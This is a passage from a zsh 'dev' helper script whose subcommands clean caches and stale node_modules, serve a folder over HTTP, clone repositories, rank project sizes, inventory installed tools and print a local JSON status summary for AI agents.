            echo "    ${DIM}${nm_hr}${NC}  $(basename "$proj")  ${DIM}(${age_days}d ago)${NC}"
            stale_nm=$((stale_nm + 1))
            stale_nm_kb=$((stale_nm_kb + nm_kb))
        fi
    done < <(find $DEV_PROJECTS -maxdepth 4 -name "node_modules" -type d -prune 2>/dev/null)
    if [ "$stale_nm" -eq 0 ]; then
        echo "    ${GREEN}None found${NC}"
    else
        local stale_hr=""
        if [ "$stale_nm_kb" -gt 1048576 ]; then
            stale_hr="$(echo "$stale_nm_kb" | awk '{printf "%.1fG", $1/1048576}')"
        else
            stale_hr="$(echo "$stale_nm_kb" | awk '{printf "%.0fM", $1/1024}')"
        fi
        echo "    ${YELLOW}${stale_nm} dirs — ${stale_hr} reclaimable${NC}"
    fi
    echo ""

    # Brew cache
    local brew_cache=$(brew --cache 2>/dev/null)
    local brew_kb="" brew_hr=""
    if [ -n "$brew_cache" ]; then
        brew_kb=$(du -sk "$brew_cache" 2>/dev/null | awk '{print $1}')
        brew_hr=$(du -sh "$brew_cache" 2>/dev/null | awk '{print $1}')
    fi
    echo "  ${BOLD}Brew Cache${NC}       ${brew_hr:-0}"

    # Pip cache
    local pip_hr=$(du -sh ~/Library/Caches/pip 2>/dev/null | awk '{print $1}')
    echo "  ${BOLD}Pip Cache${NC}        ${pip_hr:-0}"

    echo ""

    if [ "$mode" = "--force" ] || [ "$mode" = "-f" ]; then
        echo "  ${YELLOW}Cleaning...${NC}"
        echo ""

        # Docker prune
        if pgrep -x "com.docker.backend" >/dev/null 2>&1; then
            echo "  ${DIM}Docker prune...${NC}"
            docker system prune -f 2>/dev/null | grep "reclaimed" | sed 's/^/    /'
        fi

        # Delete stale node_modules (same predicate as the preview above)
        if [ "$stale_nm" -gt 0 ]; then
            echo "  ${DIM}Removing stale node_modules...${NC}"
            while IFS= read -r nmdir; do
                [ -z "$nmdir" ] && continue
                local proj=$(dirname "$nmdir")
                if _nm_reclaimable "$nmdir"; then
                    rm -rf "$nmdir"
                    echo "    ${GREEN}✓${NC} $(basename "$proj")/node_modules"
                fi
            done < <(find $DEV_PROJECTS -maxdepth 4 -name "node_modules" -type d -prune 2>/dev/null)
        fi

        # Brew cleanup
        echo "  ${DIM}Brew cleanup...${NC}"
        brew cleanup --prune=7 2>/dev/null | tail -1 | sed 's/^/    /'

        # Pip cache purge
        echo "  ${DIM}Pip cache purge...${NC}"
        pip cache purge 2>/dev/null | sed 's/^/    /'

        echo ""
        echo "  ${GREEN}Done!${NC}"
    else
        echo "  ${DIM}This is a preview. Run ${NC}${GREEN}dev clean -f${NC}${DIM} to actually clean.${NC}"
    fi
    echo ""
}

# ───────────────────────────────────────────────
#  Serve — instant HTTP server
# ───────────────────────────────────────────────
cli_serve() {
    local port="${1:-8080}"
    local dir="${2:-.}"

    # Find a free port if requested one is taken
    if ! _port_available "$port"; then
        local old_port=$port
        port=$(_port_next_free "$port")
        echo "  ${YELLOW}Port ${old_port} in use, using ${port}${NC}"
    fi

    echo ""
    echo "  ${BOLD}${CYAN}HTTP Server${NC}"
    echo "  ${DIM}─────────────────────────────────────${NC}"
    echo "  ${BOLD}Directory${NC}  $(cd "$dir" && pwd)"
    echo "  ${BOLD}URL${NC}        ${GREEN}http://localhost:${port}${NC}"
    echo ""
    echo "  ${DIM}Press Ctrl+C to stop${NC}"
    echo ""
    python3 -m http.server "$port" --directory "$dir" 2>&1
}

# ───────────────────────────────────────────────
#  Clone — clone into $DEV_PROJECTS/
# ───────────────────────────────────────────────
cli_clone() {
    local url="$1" category="$2"

    if [ -z "$url" ]; then
        echo ""
        echo "  ${RED}Usage:${NC} dev clone <url> [category]"
        echo ""
        echo "  ${DIM}Examples:${NC}"
        echo "  ${GREEN}dev clone https://github.com/user/repo${NC}"
        echo "  ${GREEN}dev clone git@github.com:user/repo.git clients${NC}"
        echo "  ${GREEN}dev clone user/repo${NC}                  ${DIM}(GitHub shorthand)${NC}"
        echo ""
        return
    fi

    # GitHub shorthand: user/repo → full URL
    if echo "$url" | grep -qE '^[a-zA-Z0-9_-]+/[a-zA-Z0-9._-]+$'; then
        url="https://github.com/${url}.git"
    fi

    # Extract repo name
    local repo_name=$(basename "$url" .git)

    # Target directory
    local target_dir="$DEV_PROJECTS"
    if [ -n "$category" ]; then
        target_dir="$DEV_PROJECTS/$category"
        mkdir -p "$target_dir"
    fi

    if [ -d "$target_dir/$repo_name" ]; then
        echo ""
        echo "  ${RED}Already exists:${NC} $target_dir/$repo_name"
        echo ""
        return
    fi

    echo ""
    echo "  ${YELLOW}Cloning ${repo_name}...${NC}"
    echo "  ${DIM}${url}${NC}"
    echo "  ${DIM}→ ${target_dir}/${repo_name}${NC}"
    echo ""
    git clone "$url" "$target_dir/$repo_name" 2>&1 | sed 's/^/  /'

    # $? here is sed's status (always 0). Check git's via pipestatus.
    if [ "${pipestatus[1]}" -eq 0 ]; then
        echo ""
        echo "  ${GREEN}Done!${NC}"
        echo "  ${DIM}Open with: dev open ${repo_name}${NC}"
    else
        echo ""
        echo "  ${RED}Clone failed${NC}  ${DIM}(check the URL / your access)${NC}"
        echo ""
        return 1
    fi
    echo ""
}

# ───────────────────────────────────────────────
#  Size — project sizes ranked
# ───────────────────────────────────────────────
cli_size() {
    local query="$1"

    if [ -n "$query" ]; then
        # Size of a specific project
        local dir; dir=$(_find_project "$query"); local rc=$?
        [ $rc -eq 2 ] && return 2   # ambiguous — candidates already listed
        if [ -z "$dir" ]; then
            echo ""; echo "  ${RED}Project not found:${NC} $query"; echo ""; return 1
        fi
        echo ""
        echo "  ${BOLD}${CYAN}$(basename "$dir")${NC}"
        echo "  ${DIM}─────────────────────────────────────${NC}"
        local total=$(du -sh "$dir" 2>/dev/null | awk '{print $1}')
        local nm=$(du -sh "$dir/node_modules" 2>/dev/null | awk '{print $1}')
        local git_size=$(du -sh "$dir/.git" 2>/dev/null | awk '{print $1}')
        echo "  ${BOLD}Total${NC}         $total"
        [ -n "$nm" ] && echo "  ${BOLD}node_modules${NC}  $nm"
        [ -n "$git_size" ] && echo "  ${BOLD}.git${NC}          $git_size"

        # Top 5 biggest dirs. Guard the glob: with NULL_GLOB an empty match
        # would leave `du` with no operands and it would scan the CWD ('.').
        echo ""
        echo "  ${BOLD}Biggest directories:${NC}"
        local -a subdirs=("$dir"/*/)
        if (( ${#subdirs} )); then
            du -sh "${subdirs[@]}" 2>/dev/null | sort -hr | head -5 | while IFS= read -r line; do
                local sz=$(echo "$line" | awk '{print $1}')
                local nm=$(basename "$(echo "$line" | awk '{print $2}')")
                printf "    ${DIM}%-8s${NC} %s\n" "$sz" "$nm"
            done
        else
            echo "    ${DIM}(no subdirectories)${NC}"
        fi
        echo ""
        return
    fi

    # Rank all projects by size
    _spin_start "scanning project sizes"

    local tmpfile=$(mktemp)
    while IFS= read -r gitdir; do
        local dir=$(dirname "$gitdir")
        local name=$(basename "$dir")
        local kb=$(du -sk "$dir" 2>/dev/null | awk '{print $1}')
        echo "$kb|$name|$dir" >> "$tmpfile"
    done < <(find $DEV_PROJECTS -name ".git" -type d -maxdepth 4 2>/dev/null)

    _spin_stop

    echo ""
    echo "  ${BOLD}${CYAN}Projects by Size${NC}"
    echo "  ${DIM}─────────────────────────────────────────────${NC}"
    echo ""

    sort -t'|' -k1 -rn "$tmpfile" | head -20 | while IFS='|' read -r kb name dir; do
        local hr=""
        if [ "$kb" -gt 1048576 ] 2>/dev/null; then
            hr=$(echo "$kb" | awk '{printf "%.1fG", $1/1048576}')
        elif [ "$kb" -gt 1024 ] 2>/dev/null; then
            hr=$(echo "$kb" | awk '{printf "%.0fM", $1/1024}')
        else
            hr="${kb}K"
        fi

        # Color by size
        local color="$GREEN"
        [ "$kb" -gt 102400 ] 2>/dev/null && color="$YELLOW"   # >100M
        [ "$kb" -gt 1048576 ] 2>/dev/null && color="$RED"      # >1G

        printf "  ${color}%-8s${NC}  ${BOLD}%-22s${NC}" "$hr" "$name"

        # Check if node_modules is the bulk
        if [ -d "$dir/node_modules" ]; then
            local nm_kb=$(du -sk "$dir/node_modules" 2>/dev/null | awk '{print $1}')
            local nm_pct=$((nm_kb * 100 / kb))
            [ "$nm_pct" -gt 50 ] 2>/dev/null && printf "  ${DIM}(${nm_pct}%% node_modules)${NC}"
        fi
        echo ""
    done

    local total_hr=$(awk -F'|' '{sum+=$1} END {if(sum>1048576) printf "%.1fG", sum/1048576; else printf "%.0fM", sum/1024}' "$tmpfile")
    local count=$(wc -l < "$tmpfile" | tr -d ' ')
    echo ""
    echo "  ${BOLD}Total:${NC} ${total_hr} across ${count} projects"
    echo ""

    rm -f "$tmpfile"
}

# ───────────────────────────────────────────────
#  Context — compact JSON for AI agents
# ───────────────────────────────────────────────
cli_context() {
    # Build a "port:name,..." map from config so the Python side doesn't hardcode
    # service ports, and pass this script's own path so `dev status` resolves even
    # when `dev` isn't on the caller's PATH (GUI-launched MCP/overlay/HUD).
    local _svcmap="" i
    for i in {1..${#SVC_NAMES[@]}}; do
        [ -n "${SVC_PORTS[$i]}" ] && _svcmap+="${SVC_PORTS[$i]}:${SVC_NAMES[$i]},"
    done
    python3 - "$DEV_PROJECTS" "$DEV_SELF" "$_svcmap" <<'PYEOF'
import subprocess, json, os, re, sys, shlex

def run(cmd, timeout=30):
    try:
        return subprocess.check_output(cmd, shell=True, text=True, stderr=subprocess.DEVNULL, timeout=timeout).strip()
    except:
        return ""

projects_dir = sys.argv[1]
DEV = shlex.quote(sys.argv[2])
svc_port_map = {}
for pair in sys.argv[3].split(",") if len(sys.argv) > 3 else []:
    if ":" in pair:
        pnum, pname = pair.split(":", 1)
        if pnum:
            svc_port_map[pnum] = pname
ctx = {}

# Services
svc_out = run(f"{DEV} status 2>/dev/null")
svcs = {}
for line in svc_out.split("\n"):
    line = re.sub(r'\x1b\[[0-9;]*m', '', line).strip()
    parts = line.split()
    if len(parts) >= 2 and parts[-1] in ("on", "off"):
        svcs[parts[0]] = parts[-1]
ctx["services"] = svcs

# Ports — compact
port_lines = run("lsof -iTCP -sTCP:LISTEN -nP 2>/dev/null | awk 'NR>1' | grep -iE 'node|python|mongod|ollama|com\\.docke|docker|Electron|ruby|java|deno'")
ports = []
pids_seen = set()
all_pids = []
seen_pairs = set()   # dedupe dual-stack (IPv4+IPv6) listeners: same pid+port twice
for line in port_lines.split("\n"):
    if not line: continue
    parts = line.split()
    if len(parts) < 9: continue
    proc, pid = parts[0], parts[1]
    addr = parts[-2] if parts[-1] == "(LISTEN)" else parts[-1]
    m = re.search(r':(\d+)$', addr)
    if not m: continue
    port = int(m.group(1))
    if (pid, port) in seen_pairs:
        continue
    seen_pairs.add((pid, port))
    if pid not in pids_seen:
        pids_seen.add(pid)
        all_pids.append(pid)
    ports.append({"proc": proc, "pid": int(pid), "port": port})

# Batch resolve PIDs to the git project enclosing their WORKING DIRECTORY only
# (`-a -d cwd`), so a port is never mislabelled with an unrelated project that a
# stray open file happens to sit in.
pid_map = {}
if all_pids:
    csv = ",".join(all_pids)
    cwd_data = run(f"lsof -a -d cwd -p {csv} -Fpn 2>/dev/null")
    cur = ""
    for cl in cwd_data.split("\n"):
        if cl.startswith("p"): cur = cl[1:]
        elif cl.startswith("n"):
            p = cl[1:]
            while p and p != "/":
                if os.path.isdir(os.path.join(p, ".git")):
                    pid_map[cur] = p   # full path
                    break
                p = os.path.dirname(p)

for p in ports:
    pid_s = str(p["pid"])
    svc = svc_port_map.get(str(p["port"]))
    if svc:
        p["project"] = svc
    elif pid_s in pid_map:
        p["project"] = os.path.basename(pid_map[pid_s])
        p["path"] = pid_map[pid_s]   # the actual folder
    else:
        p["project"] = p["proc"]     # honest fallback — no guessed folder
    del p["proc"]

ctx["ports"] = ports

# System — minimal
# macOS reports the FIRST top sample's CPU as a since-boot average; only the
# second sample is live. Sample twice 1s apart and keep the last of each line
# (mirrors _system_snapshot so `dev context` agrees with `dev system`).
top = run("top -l 2 -n 0 -s 1 2>/dev/null")
cpu_all = re.findall(r'CPU usage: (.+)', top)
mem_all = re.findall(r'PhysMem: (.+)', top)
disk = run("df -h / | awk 'NR==2 {printf \"%s/%s (%s free)\", $3, $2, $4}'")
ctx["system"] = {
    "cpu": cpu_all[-1] if cpu_all else "",
    "mem": mem_all[-1] if mem_all else "",
    "disk": disk
}

# Dirty repos — names only. Match `dev dirty`: a repo counts if it has
# working-tree changes, unpushed commits, or stashes. Discover with `find`
# (not a pruning os.walk) so repos nested inside another repo aren't
# silently dropped at the outer .git.
dirty = []
gitdirs = run(f"find {shlex.quote(projects_dir)} -name .git -type d -maxdepth 4 2>/dev/null")
for gd in gitdirs.split("\n"):
    if not gd:
        continue
    repo = os.path.dirname(gd)
    rq = shlex.quote(repo)
    st = run(f"git -C {rq} status --porcelain", timeout=5)
    ahead = run(f"git -C {rq} rev-list --count @{{u}}..HEAD", timeout=5)
    stash = run(f"git -C {rq} stash list", timeout=5)
    if st or (ahead.isdigit() and int(ahead) > 0) or stash:
        dirty.append(os.path.basename(repo))
ctx["dirty_repos"] = dirty

print(json.dumps(ctx))
PYEOF
}

cli_tools() {
    local sub="$1"
    case "$sub" in
        refresh|--refresh|-r)
            echo ""
            echo "  ${BOLD}${CYAN}Refreshing inventory${NC} ${DIM}(probing the live system — may take ~30s)${NC}"
            echo "  ${DIM}─────────────────────────────────────${NC}"
            local report
            report="$(python3 - "$DEV_DEVTOOLS" <<'PYEOF'
import json, sys, os, re, subprocess, shutil
from datetime import datetime

path = sys.argv[1]
old = {}
if os.path.exists(path):
    try:
        with open(path) as f: old = json.load(f)
    except Exception: old = {}

def sh(cmd, timeout=10):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
        return (r.stdout + "\n" + r.stderr).strip()
    except Exception:
        return ""

def ver(binname, cmd):
    if not shutil.which(binname): return None
    out = sh(cmd)
    if not out: return None
    m = re.search(r'(\d+\.\d+[\w.\-]*)', out)
    return m.group(1) if m else out.splitlines()[0].strip()

# Only auto-detectable CLI tools are regenerated; curated sections are preserved.
PROBES = {
    "languages": {"node":("node","node --version"), "python":("python3","python3 --version"),
        "deno":("deno","deno --version"), "go":("go","go version"), "rust":("rustc","rustc --version"),
        "ruby":("ruby","ruby --version"), "php":("php","php --version"), "dart":("dart","dart --version"),
        "flutter":("flutter","flutter --version"), "cpp":("clang","clang --version")},
    "package_managers": {"npm":("npm","npm --version"), "pnpm":("pnpm","pnpm --version"),
        "yarn":("yarn","yarn --version"), "pip":("pip3","pip3 --version"), "pipx":("pipx","pipx --version"),
        "homebrew":("brew","brew --version"), "pyenv":("pyenv","pyenv --version"),
        "cargo":("cargo","cargo --version"), "gem":("gem","gem --version")},
    "version_control": {"git":("git","git --version"), "gh":("gh","gh --version")},
    "cloud_cli": {"aws":("aws","aws --version"), "azure":("az","az --version"),
        "vercel":("vercel","vercel --version"), "firebase":("firebase","firebase --version"),
        "gcloud":("gcloud","gcloud --version")},
    "containers": {"docker":("docker","docker --version"), "podman":("podman","podman --version")},
    "networking": {"ngrok":("ngrok","ngrok --version"), "tailscale":("tailscale","tailscale version")},
    "media_tools": {"ffmpeg":("ffmpeg","ffmpeg -version"), "yt_dlp":("yt-dlp","yt-dlp --version")},
    "terminal_tools": {"glow":("glow","glow --version")},
}
regen = {}
for cat, tools in PROBES.items():
    got = {}
    for key, (b, cmd) in tools.items():
        v = ver(b, cmd)
        if v: got[key] = v
    if got: regen[cat] = got

uname_sr = sh("uname -sr") or ""
osname = f"macOS ({uname_sr})" if sys.platform == "darwin" else uname_sr
oldsys = old.get("system", {}) if isinstance(old.get("system"), dict) else {}
system = {
    "os": osname,
    "arch": sh("uname -m"),
    "machine": oldsys.get("machine") or sh("sysctl -n hw.model"),
    "shell": os.path.basename(os.environ.get("SHELL", "")),
}

old_tools = old.get("tools", {}) if isinstance(old.get("tools"), dict) else {}
new_tools = dict(old_tools)   # preserve curated categories (apps/security/custom_tools/pip lists…)
new_tools.update(regen)       # overwrite the auto-detected ones with live values

if shutil.which("ollama"):
    models = [l.split()[0] for l in sh("ollama list").splitlines()[1:] if l.strip()]
    if models:
        aiml = dict(new_tools.get("ai_ml", {})) if isinstance(new_tools.get("ai_ml"), dict) else {}
        aiml["ollama_models"] = sorted(models)
        new_tools["ai_ml"] = aiml

out = {
    "generated": datetime.now().strftime("%Y-%m-%d"),
    "system": system,
    "applications": old.get("applications", {}),  # curated GUI apps — not auto-detectable
    "tools": new_tools,
}
if os.path.exists(path):
    try: shutil.copy2(path, path + ".bak")
    except Exception: pass
with open(path, "w") as f:
    json.dump(out, f, indent=2); f.write("\n")

det = sum(len(v) for v in regen.values())
print(f"Detected {det} tools live across {len(regen)} categories:")
for cat, got in regen.items():
    print(f"  {cat}: {', '.join(sorted(got))}")
PYEOF
)"
            if [ $? -eq 0 ] && [ -n "$report" ]; then
                echo "$report" | sed 's/^/  /'
                echo ""
                echo "  ${GREEN}✓${NC} Wrote ${DIM}${DEV_DEVTOOLS}${NC} ${DIM}(previous saved as devtools.json.bak)${NC}"
                echo "  ${DIM}Curated sections (applications, security, custom_tools…) were preserved.${NC}"
            else
                echo "  ${RED}✗ refresh failed${NC}"
                return 1
            fi
            echo ""
            ;;
        ""|--help|-h)
            echo ""
            echo "  ${BOLD}${CYAN}dev tools${NC} — installed-tool inventory ${DIM}(devtools.json)${NC}"
            echo "  ${DIM}─────────────────────────────────────${NC}"
            if [ -f "$DEV_DEVTOOLS" ]; then
                python3 - "$DEV_DEVTOOLS" <<'PYEOF' 2>/dev/null
import json, sys
try: d = json.load(open(sys.argv[1]))
except Exception: print("  (no readable inventory — run: dev tools --refresh)"); sys.exit()
t = d.get("tools", {})
items = sum(len(v) for v in t.values() if isinstance(v, dict))
apps = sum(len(v) for v in d.get("applications", {}).values() if isinstance(v, dict))
print(f"  generated {d.get('generated','?')}  ·  {len(t)} categories · {items} tools · {apps} apps")
PYEOF
            else
                echo "  ${DIM}No inventory yet.${NC}"
            fi
            echo ""
            echo "  ${GREEN}dev tools --refresh${NC}   Rebuild auto-detected sections from this machine"
            echo "  ${GREEN}dev search <query>${NC}    Search the inventory"
            echo "  ${DIM}Browse it in the TUI:${NC} ${GREEN}dev${NC} ${DIM}→ Inventory${NC}"
            echo ""
            ;;
        *)
            echo "  ${DIM}Usage: dev tools [--refresh]${NC}"
            ;;
    esac
}

# ───────────────────────────────────────────────
#  Entry point
# ───────────────────────────────────────────────
case $1 in
    cli)
        case $2 in
            start)  start_service "$3" ;;
            stop)   stop_service "$3" ;;
            status) cli_status ;;
            info)   show_info ;;
            help)   cli_help ;;
            *)
                echo ""
                echo "  ${RED}Unknown:${NC} dev cli $2"
                echo "  ${DIM}dev cli [start|stop|status|info|help]${NC}"
                echo ""
                exit 1
                ;;
        esac
        ;;
    start)
        start_service "$2"; _exit_rc=$?
        echo ""
        echo "  ${DIM}Check status:  dev status${NC}"
        echo "  ${DIM}Full menu:     dev${NC}"
        echo ""
        exit $_exit_rc
        ;;
    stop)
        stop_service "$2"; _exit_rc=$?
        echo ""
        echo "  ${DIM}Check status:  dev status${NC}"
        echo "  ${DIM}Full menu:     dev${NC}"
        echo ""
        exit $_exit_rc
        ;;
    restart)
        restart_service "$2"; _exit_rc=$?
        echo ""
        echo "  ${DIM}Check status:  dev status${NC}"
        echo ""
        exit $_exit_rc
        ;;
    toggle)
        if [ -z "$2" ]; then
            echo ""
            echo "  ${RED}Usage:${NC} dev toggle <service>"
            echo "  ${DIM}Services: $(_svc_list)${NC}"
            echo ""
            _exit_rc=2
        elif [ "$2" = "all" ]; then
            # Toggling a mixed set is ambiguous (and could mass-start
            # services) — make the intent explicit instead
            echo ""
            echo "  ${RED}toggle doesn't accept 'all'${NC} — use ${GREEN}dev start all${NC} / ${GREEN}dev stop all${NC}"
            echo ""
            _exit_rc=2
        elif [ "$(svc_status "$2")" = "on" ]; then
            stop_service "$2"; _exit_rc=$?
        else
            start_service "$2"; _exit_rc=$?
        fi
        exit $_exit_rc
        ;;
    status) cli_status ;;
    context) trap - INT TERM EXIT; cli_context ;;
    logs)   cli_logs "$2" "$3" ;;
    info)   show_info ;;
    search) cli_search "$2" ;;
    tools)  cli_tools "$2" ;;
    models) cli_models ;;
    system) cli_system "$2" ;;
    ip)     cli_ip ;;
    open)   cli_open "$2" ;;
    run)    cli_run "$2" ;;
    port|ports) cli_port "$2" "$3" "$4" "$5" ;;
    docker) [ "$2" = "stats" ] && cli_docker_stats || { echo ""; echo "  ${DIM}Usage: dev docker stats${NC}"; echo ""; } ;;
    update-all) cli_update_all ;;
    top)    cli_top ;;
    disk)   cli_disk ;;
    tokens|tok) cli_tokens "${@:2}" ;;
    init)   cli_init "$2" "$3" ;;
    deploy) cli_deploy "$2" ;;
    env)    cli_env "$2" "$3" ;;
    doctor) cli_doctor ;;
    dirty)  cli_dirty ;;
    clean)  cli_clean "$2" ;;
    serve)  cli_serve "$2" "$3" ;;
    clone)  cli_clone "$2" "$3" ;;
    size)   cli_size "$2" ;;
    backup) cli_backup ;;
    help|-h|--help) cli_help ;;
    "")
        # Warm slow network caches in the background while the user navigates
        _prewarm_net >/dev/null 2>&1 &!
        [ -x "$_CCTOK" ] && { "$_CCTOK" refresh >/dev/null 2>&1 &! }
        menu_main
        ;;
    *)
        echo ""
        echo "  ${RED}Unknown command:${NC} $1"
        echo ""
        echo "  ${DIM}Run ${NC}${GREEN}dev${NC}${DIM} for interactive menu or ${NC}${GREEN}dev help${NC}${DIM} for commands${NC}"
        echo ""
        exit 1
        ;;
esac
